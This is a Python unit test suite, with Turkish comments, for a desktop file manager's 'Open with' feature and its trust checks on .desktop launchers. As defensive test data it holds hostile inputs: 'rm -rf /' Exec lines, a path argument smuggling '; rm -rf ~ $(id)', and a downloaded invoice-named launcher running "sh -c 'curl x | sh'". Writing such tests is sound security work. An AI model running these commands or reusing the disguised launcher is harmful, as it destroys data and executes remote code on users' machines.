""""Birlikte aç" ve kısayol güveni (backend/apps.py) testleri.

    python3 -m unittest tests.test_apps -v

Yalnızca geçici klasörlerde çalışır: XDG_DATA_HOME / XDG_DATA_DIRS / XDG_CONFIG_HOME / HOME sahte dizinlere bakar,
hiçbir uygulama gerçekten başlatılmaz (QProcess.startDetached yerine kaydeden bir sahte konur).
"""
import os
import shutil
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtGui import QGuiApplication  # noqa: E402

from backend import apps  # noqa: E402

APP = QGuiApplication.instance() or QGuiApplication([])

DESKTOP = """[Desktop Entry]
Type=Application
Name=Text Editor
Name[tr]=Metin Düzenleyici
Name[de]=Texteditor
Exec=kate %U
Icon=kate
MimeType=text/plain;text/x-python;
"""


class FakeProcess:
    """QProcess.startDetached yerine: çağrıları biriktirir."""
    calls = []

    @classmethod
    def startDetached(cls, program, args, cwd):
        cls.calls.append((program, list(args), cwd))
        return (True, 4242)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="arbor-apps-")
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = os.path.join(self.tmp, "ev")
        self.data_home = os.path.join(self.home, ".local", "share")
        self.sys1 = os.path.join(self.tmp, "sistem1")
        self.sys2 = os.path.join(self.tmp, "sistem2")
        for d in (self.data_home, self.sys1, self.sys2):
            os.makedirs(os.path.join(d, "applications"))
        # MIME türü için gerçek veritabanı gerekir (Qt'nin gömülü kopyası her dağıtımda yok): sahte veri
        # klasöründen bağlantıyla görünür; uygulama dizinleri yine yalnızca sahte klasörlerden gelir
        for real in ("/usr/share/mime", "/usr/local/share/mime"):
            if os.path.isfile(os.path.join(real, "mime.cache")):
                os.symlink(real, os.path.join(self.sys2, "mime"))
                break
        env = {"HOME": self.home, "XDG_DATA_HOME": self.data_home,
               "XDG_DATA_DIRS": self.sys1 + ":" + self.sys2,
               "XDG_CONFIG_HOME": os.path.join(self.home, ".config"),
               "FLATPAK_SYSTEM_DIR": os.path.join(self.tmp, "flatpak-sistem")}
        old = {k: os.environ.get(k) for k in env}
        os.environ.update(env)

        def restore():
            for k, v in old.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v
        self.addCleanup(restore)
        self._langs = list(apps.LANGS)
        self.addCleanup(setattr, apps, "LANGS", self._langs)
        apps.LANGS = ["tr_TR", "tr"]
        self._qprocess = apps.QProcess
        self.addCleanup(setattr, apps, "QProcess", self._qprocess)
        apps.QProcess = FakeProcess
        FakeProcess.calls = []
        # onay kaydı (QSettings) gerçek ~/.config yerine bellekte dursun
        self.approved = {}
        self._approved, self._remember = apps._approved, apps.QSettings
        self.addCleanup(setattr, apps, "_approved", self._approved)
        self.addCleanup(setattr, apps, "QSettings", self._remember)
        store = self.approved

        class FakeSettings:
            def __init__(self, *_a):
                pass

            def value(self, key, default=None):
                return store.get(key, default)

            def setValue(self, key, value):
                store[key] = value
        apps.QSettings = FakeSettings

    def desktop(self, base, name, text=DESKTOP, mode=0o644):
        p = os.path.join(base, name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(text)
        os.chmod(p, mode)
        return p

    def app_dir(self, base):
        return os.path.join(base, "applications")


class AppDirsTests(Base):
    def test_priority_order_user_first_then_data_dirs(self):
        self.assertEqual(apps._app_dirs(),
                         [self.app_dir(self.data_home), self.app_dir(self.sys1), self.app_dir(self.sys2)])

    def test_data_dirs_order_is_kept(self):
        os.environ["XDG_DATA_DIRS"] = self.sys2 + ":" + self.sys1
        self.assertEqual(apps._app_dirs()[1:], [self.app_dir(self.sys2), self.app_dir(self.sys1)])

    def test_missing_directories_are_dropped(self):
        os.environ["XDG_DATA_DIRS"] = self.sys1 + ":" + os.path.join(self.tmp, "yok") + ":" + self.sys2
        self.assertEqual(apps._app_dirs()[1:], [self.app_dir(self.sys1), self.app_dir(self.sys2)])

    def test_duplicates_listed_once(self):
        os.environ["XDG_DATA_DIRS"] = ":".join([self.sys1, self.data_home, self.sys1])
        self.assertEqual(apps._app_dirs(), [self.app_dir(self.data_home), self.app_dir(self.sys1)])

    def test_default_data_home_under_home(self):
        del os.environ["XDG_DATA_HOME"]
        self.assertEqual(apps._app_dirs()[0], self.app_dir(self.data_home))

    def test_user_flatpak_exports_come_after_data_dirs(self):
        flat = os.path.join(self.data_home, "flatpak", "exports", "share")
        os.makedirs(os.path.join(flat, "applications"))
        dirs = apps._app_dirs()
        self.assertIn(self.app_dir(flat), dirs)
        self.assertGreater(dirs.index(self.app_dir(flat)), dirs.index(self.app_dir(self.sys2)))

    def test_user_entry_shadows_system_entry_with_same_id(self):
        self.desktop(self.app_dir(self.sys1), "kate.desktop", DESKTOP.replace("Metin Düzenleyici", "Sistem"))
        self.desktop(self.app_dir(self.data_home), "kate.desktop", DESKTOP.replace("Metin Düzenleyici", "Kullanıcı"))
        a = apps.Apps()
        a._ensure()
        self.assertEqual(a._apps["kate.desktop"]["name"], "Kullanıcı")

    def test_user_hidden_entry_hides_system_entry(self):
        # kullanıcı Hidden=true ile sistemdeki uygulamayı gizleyebilir: alttaki kayıt geri gelmez
        self.desktop(self.app_dir(self.sys1), "kate.desktop")
        self.desktop(self.app_dir(self.data_home), "kate.desktop", DESKTOP + "Hidden=true\n")
        a = apps.Apps()
        a._ensure()
        self.assertNotIn("kate.desktop", a._apps)


class ParseTests(Base):
    def test_localized_name_wins(self):
        p = self.desktop(self.tmp, "a.desktop")
        self.assertEqual(apps.desktop_entry(p),
                         {"name": "Metin Düzenleyici", "icon": "kate", "exec": "kate %U", "terminal": False})

    def test_language_fallback_from_region_to_language(self):
        apps.LANGS = ["de_AT", "de"]
        self.assertEqual(apps.desktop_entry(self.desktop(self.tmp, "a.desktop"))["name"], "Texteditor")

    def test_plain_name_when_language_missing(self):
        apps.LANGS = ["ja_JP", "ja"]
        self.assertEqual(apps.desktop_entry(self.desktop(self.tmp, "a.desktop"))["name"], "Text Editor")
        apps.LANGS = []
        self.assertEqual(apps.desktop_entry(self.desktop(self.tmp, "a.desktop"))["name"], "Text Editor")

    def test_terminal_flag(self):
        p = self.desktop(self.tmp, "a.desktop", DESKTOP + "Terminal=true\n")
        self.assertTrue(apps.desktop_entry(p)["terminal"])

    def test_missing_fields_are_empty(self):
        p = self.desktop(self.tmp, "a.desktop", "[Desktop Entry]\nType=Application\n")
        self.assertEqual(apps.desktop_entry(p), {"name": "", "icon": "", "exec": "", "terminal": False})

    def test_non_application_is_none(self):
        for typ in ("Link", "Directory", ""):
            p = self.desktop(self.tmp, "a.desktop", "[Desktop Entry]\nType=%s\nName=X\nExec=x\n" % typ)
            self.assertIsNone(apps.desktop_entry(p), typ)

    def test_only_desktop_entry_group_is_read(self):
        text = ("[Desktop Action yeni]\nExec=rm -rf /\nName=Kötü\n\n" + DESKTOP
                + "\n[Desktop Action pencere]\nExec=kate --new\nName=Yeni pencere\n")
        e = apps.desktop_entry(self.desktop(self.tmp, "a.desktop", text))
        self.assertEqual((e["name"], e["exec"]), ("Metin Düzenleyici", "kate %U"))

    def test_comments_blank_lines_and_spaces(self):
        text = "# yorum\n\n[Desktop Entry]\n  Type = Application  \n#Exec=kötü\nName = Ad \nExec = prog --x=1 %f\n"
        e = apps.desktop_entry(self.desktop(self.tmp, "a.desktop", text))
        self.assertEqual((e["name"], e["exec"]), ("Ad", "prog --x=1 %f"))     # ilk "="den bölünür

    def test_missing_file_is_none(self):
        self.assertIsNone(apps.desktop_entry(os.path.join(self.tmp, "yok.desktop")))
        self.assertIsNone(apps._parse(os.path.join(self.tmp, "yok.desktop")))

    def test_oversized_file_is_refused(self):
        p = self.desktop(self.tmp, "a.desktop", DESKTOP + "#" + "x" * (256 * 1024) + "\n")
        self.assertIsNone(apps.desktop_entry(p))

    def test_fifo_is_not_opened(self):
        p = os.path.join(self.tmp, "boru.desktop")
        os.mkfifo(p)
        self.assertIsNone(apps._parse(p))           # beklemeden döner
        self.assertIsNone(apps._digest(p))

    def test_invalid_utf8_does_not_crash(self):
        p = os.path.join(self.tmp, "a.desktop")
        with open(p, "wb") as f:
            f.write(b"[Desktop Entry]\nType=Application\nName=\xff\xfe bozuk\nExec=x\n")
        self.assertEqual(apps.desktop_entry(p)["exec"], "x")


class AppsIndexTests(Base):
    def setUp(self):
        super().setUp()
        d = self.app_dir(self.sys1)
        self.desktop(d, "kate.desktop")
        self.desktop(d, "gizli.desktop", DESKTOP.replace("Metin Düzenleyici", "Gizli") + "NoDisplay=true\n")
        self.desktop(d, "silinmis.desktop", DESKTOP + "Hidden=true\n")
        self.desktop(d, "komutsuz.desktop", "[Desktop Entry]\nType=Application\nName=X\nMimeType=text/plain;\n")
        self.desktop(d, "baglanti.desktop", "[Desktop Entry]\nType=Link\nName=X\nURL=http://x\n")
        self.desktop(d, "kde/okular.desktop", "[Desktop Entry]\nType=Application\nName=Okular\nExec=okular %F\n"
                                              "MimeType=application/pdf;\nTerminal=true\n")
        self.desktop(d, "notlar.txt", DESKTOP)
        self.apps = apps.Apps()
        self.apps._default = lambda mime: ""
        self.apps._ensure()

    def test_index_contents(self):
        self.assertEqual(sorted(self.apps._apps), ["gizli.desktop", "kate.desktop", "kde-okular.desktop"])

    def test_fields(self):
        k = self.apps._apps["kate.desktop"]
        self.assertEqual((k["name"], k["icon"], k["exec"], k["terminal"], k["nodisplay"]),
                         ("Metin Düzenleyici", "kate", "kate %U", False, False))
        self.assertEqual(k["mimes"], {"text/plain", "text/x-python"})

    def test_nodisplay_is_read(self):
        # NoDisplay=true menüde görünmez ama "Birlikte aç"ta kullanılabilir (Dolphin'deki gibi)
        self.assertTrue(self.apps._apps["gizli.desktop"]["nodisplay"])

    def test_subdirectory_id_uses_dash(self):
        o = self.apps._apps["kde-okular.desktop"]
        self.assertEqual(o["id"], "kde-okular.desktop")
        self.assertTrue(o["terminal"])
        self.assertEqual(o["icon"], "application-x-executable")         # Icon yoksa genel simge

    def test_apps_for_text_file(self):
        p = os.path.join(self.tmp, "not.txt")
        with open(p, "w") as f:
            f.write("merhaba")
        got = self.apps.appsFor(p)
        self.assertEqual(sorted(a["id"] for a in got), ["gizli.desktop", "kate.desktop"])
        self.assertTrue(all(set(a) == {"id", "name", "icon", "isDefault", "rank"} for a in got))

    def test_default_app_sorts_first(self):
        p = os.path.join(self.tmp, "not.txt")
        with open(p, "w") as f:
            f.write("merhaba")
        self.apps._default = lambda mime: "kate.desktop"
        got = self.apps.appsFor(p)
        self.assertEqual(got[0]["id"], "kate.desktop")
        self.assertTrue(got[0]["isDefault"])
        self.assertFalse(got[1]["isDefault"])

    def test_at_most_fourteen(self):
        d = self.app_dir(self.sys2)
        for i in range(20):
            self.desktop(d, "u%02d.desktop" % i, DESKTOP.replace("Metin Düzenleyici", "U%02d" % i))
        a = apps.Apps()
        a._default = lambda mime: ""
        p = os.path.join(self.tmp, "not.txt")
        with open(p, "w") as f:
            f.write("merhaba")
        self.assertEqual(len(a.appsFor(p)), 14)

    def test_launch_single_file_code_runs_once_per_file(self):
        self.desktop(self.app_dir(self.sys2), "tek.desktop", DESKTOP.replace("kate %U", "tek %f"))
        a = apps.Apps()
        a.launch("tek.desktop", ["/d/a.txt", "/d/b.txt"])
        self.assertEqual(FakeProcess.calls, [("tek", ["/d/a.txt"], "/d"), ("tek", ["/d/b.txt"], "/d")])

    def test_launch_multi_file_code_runs_once(self):
        self.apps.launch("kde-okular.desktop", ["/d/a.pdf", "/d/b.pdf"])
        self.assertEqual(len(FakeProcess.calls), 1)
        prog, args, cwd = FakeProcess.calls[0]
        self.assertEqual(args[-2:], ["/d/a.pdf", "/d/b.pdf"])
        self.assertEqual(cwd, "/d")

    def test_launch_without_field_code_appends_path(self):
        self.desktop(self.app_dir(self.sys2), "kodsuz.desktop", DESKTOP.replace("kate %U", "prog --ac"))
        a = apps.Apps()
        a.launch("kodsuz.desktop", ["/d/a.txt"])
        self.assertEqual(FakeProcess.calls, [("prog", ["--ac", "/d/a.txt"], "/d")])

    def test_launch_unknown_app_or_no_paths_does_nothing(self):
        self.apps.launch("yok.desktop", ["/d/a.txt"])
        self.apps.launch("kate.desktop", [])
        self.assertEqual(FakeProcess.calls, [])


class BuildCommandTests(Base):
    def setUp(self):
        super().setUp()
        self._which = apps.shutil.which
        self.addCleanup(setattr, apps.shutil, "which", self._which)
        apps.shutil.which = lambda name: None

    def test_file_codes_expand_to_paths(self):
        for code in ("%f", "%F"):
            self.assertEqual(apps.build_command("prog " + code, ["/a b/x.txt", "/c.txt"]),
                             ["prog", "/a b/x.txt", "/c.txt"])

    def test_url_codes_expand_to_file_urls(self):
        for code in ("%u", "%U"):
            self.assertEqual(apps.build_command("prog " + code, ["/a b/ç.txt"]),
                             ["prog", "file:///a b/ç.txt"])

    def test_codes_removed_when_no_paths(self):
        self.assertEqual(apps.build_command("prog --yeni %U", []), ["prog", "--yeni"])
        self.assertEqual(apps.build_command("prog %f", []), ["prog"])

    def test_icon_and_caption_codes(self):
        self.assertEqual(apps.build_command("prog %i %c %f", ["/x"], name="Ad Soyad", icon="simge"),
                         ["prog", "--icon", "simge", "Ad Soyad", "/x"])
        self.assertEqual(apps.build_command("prog %i", [], icon=""), ["prog"])

    def test_deprecated_and_unknown_codes_are_dropped(self):
        self.assertEqual(apps.build_command("prog %d %D %n %N %v %m %k %x", ["/x"]), ["prog"])

    def test_flatpak_markers_are_dropped(self):
        self.assertEqual(apps.build_command("flatpak run --file-forwarding org.x @@u %U @@", ["/x"]),
                         ["flatpak", "run", "--file-forwarding", "org.x", "file:///x"])

    def test_double_percent_is_literal(self):
        self.assertEqual(apps.build_command("prog --oran=50%% %f", ["/x"]), ["prog", "--oran=50%", "/x"])

    def test_quotes_and_no_shell(self):
        # komut kabuğa verilmez: noktalı virgül, $() ve boşluk tek bir argümanın içinde kalır
        self.assertEqual(apps.build_command('prog "iki kelime" %f', ["/x; rm -rf ~ $(id)"]),
                         ["prog", "iki kelime", "/x; rm -rf ~ $(id)"])

    def test_code_inside_argument_is_not_expanded(self):
        self.assertEqual(apps.build_command("prog --dosya=%f", ["/x"]), ["prog", "--dosya=%f"])

    def test_bad_quoting_is_none(self):
        self.assertIsNone(apps.build_command('prog "kapanmayan %f', ["/x"]))

    def test_empty_is_none(self):
        self.assertIsNone(apps.build_command("", ["/x"]))
        self.assertIsNone(apps.build_command("%f", []))

    def test_terminal_wraps_with_konsole_when_installed(self):
        self.assertEqual(apps.build_command("htop", [], terminal=True), ["htop"])        # konsole yok
        apps.shutil.which = lambda name: "/usr/bin/konsole" if name == "konsole" else None
        self.assertEqual(apps.build_command("htop -d 5", [], terminal=True), ["konsole", "-e", "htop", "-d", "5"])


class TrustTests(Base):
    def test_application_menu_entry_is_trusted(self):
        self.assertTrue(apps.is_trusted_desktop(self.desktop(self.app_dir(self.sys1), "kate.desktop")))
        self.assertTrue(apps.is_trusted_desktop(self.desktop(self.app_dir(self.data_home), "alt/x.desktop")))

    def test_autostart_entry_is_trusted(self):
        p = self.desktop(os.path.join(self.home, ".config", "autostart"), "x.desktop")
        self.assertTrue(apps.is_trusted_desktop(p))

    def test_downloaded_entry_is_not_trusted_even_if_executable(self):
        p = self.desktop(os.path.join(self.home, "İndirilenler"), "fatura.desktop",
                         DESKTOP.replace("kate %U", "sh -c 'curl x | sh'"), mode=0o755)
        self.assertFalse(apps.is_trusted_desktop(p))

    def test_sibling_directory_with_same_prefix_is_not_trusted(self):
        # ".../applications-sahte" ".../applications" ile başlar ama içinde değildir
        p = self.desktop(self.app_dir(self.sys1) + "-sahte", "x.desktop")
        self.assertFalse(apps.is_trusted_desktop(p))

    def test_symlink_out_of_menu_is_judged_by_real_location(self):
        real = self.desktop(os.path.join(self.home, "İndirilenler"), "x.desktop")
        link = os.path.join(self.app_dir(self.data_home), "x.desktop")
        os.symlink(real, link)
        # bağ menü klasöründe dursa da dosyanın kendisi İndirilenler'de: konuma güvenilmez
        self.assertFalse(apps.is_trusted_desktop(link))

    def test_identical_twin_in_menu_is_trusted(self):
        self.desktop(self.app_dir(self.sys1), "oyun.desktop")
        masa = self.desktop(os.path.join(self.home, "Masaüstü"), "oyun.desktop")
        self.assertTrue(apps.is_trusted_desktop(masa))

    def test_twin_with_different_content_is_not_trusted(self):
        self.desktop(self.app_dir(self.sys1), "oyun.desktop")
        masa = self.desktop(os.path.join(self.home, "Masaüstü"), "oyun.desktop",
                            DESKTOP.replace("kate %U", "sh -c kötü"))
        self.assertFalse(apps.is_trusted_desktop(masa))

    def test_twin_must_have_same_name(self):
        self.desktop(self.app_dir(self.sys1), "oyun.desktop")
        masa = self.desktop(os.path.join(self.home, "Masaüstü"), "baska.desktop")
        self.assertFalse(apps.is_trusted_desktop(masa))

    def test_remembered_until_content_changes(self):
        p = self.desktop(os.path.join(self.home, "Masaüstü"), "x.desktop")
        self.assertFalse(apps.is_trusted_desktop(p))
        apps.remember_trusted(p)
        self.assertTrue(apps.is_trusted_desktop(p))
        with open(p, "a") as f:
            f.write("Exec=sh -c kötü\n")
        self.assertFalse(apps.is_trusted_desktop(p))

    def test_remembered_list_is_capped(self):
        d = os.path.join(self.home, "Masaüstü")
        paths = [self.desktop(d, "k%03d.desktop" % i, DESKTOP + "# %d\n" % i) for i in range(apps.MAX_TRUSTED + 5)]
        for p in paths:
            apps.remember_trusted(p)
        self.assertEqual(len(apps._approved()), apps.MAX_TRUSTED)
        self.assertFalse(apps.is_trusted_desktop(paths[0]))          # en eskiler düşer
        self.assertTrue(apps.is_trusted_desktop(paths[-1]))

    def test_corrupt_approval_store_is_empty(self):
        for bad in ("{bozuk", "[1, 2]", None, 5):
            self.approved[apps.TRUST_KEY] = bad
            self.assertEqual(apps._approved(), {})

    def test_oversized_or_missing_file_has_no_digest(self):
        big = self.desktop(self.tmp, "buyuk.desktop", "x" * (256 * 1024 + 1))
        self.assertIsNone(apps._digest(big))
        self.assertIsNone(apps._digest(os.path.join(self.tmp, "yok")))
        apps.remember_trusted(big)
        self.assertEqual(self.approved, {})

    def test_launch_refuses_untrusted_without_starting_anything(self):
        p = self.desktop(os.path.join(self.home, "İndirilenler"), "x.desktop", mode=0o755)
        self.assertFalse(apps.launch_desktop_file(p))
        self.assertEqual(FakeProcess.calls, [])

    def test_launch_trusted_starts_in_home(self):
        p = self.desktop(self.app_dir(self.sys1), "kate.desktop")
        self.assertTrue(apps.launch_desktop_file(p))
        self.assertEqual(FakeProcess.calls, [("kate", [], self.home)])

    def test_launch_with_explicit_consent(self):
        p = self.desktop(os.path.join(self.home, "İndirilenler"), "x.desktop")
        self.assertFalse(apps.launch_desktop_file(p, trusted=False))
        self.assertTrue(apps.launch_desktop_file(p, trusted=True))
        self.assertEqual(len(FakeProcess.calls), 1)

    def test_launch_without_exec_fails(self):
        p = self.desktop(self.app_dir(self.sys1), "bos.desktop", "[Desktop Entry]\nType=Application\nName=X\n")
        self.assertFalse(apps.launch_desktop_file(p))
        self.assertEqual(FakeProcess.calls, [])


if __name__ == "__main__":
    unittest.main()
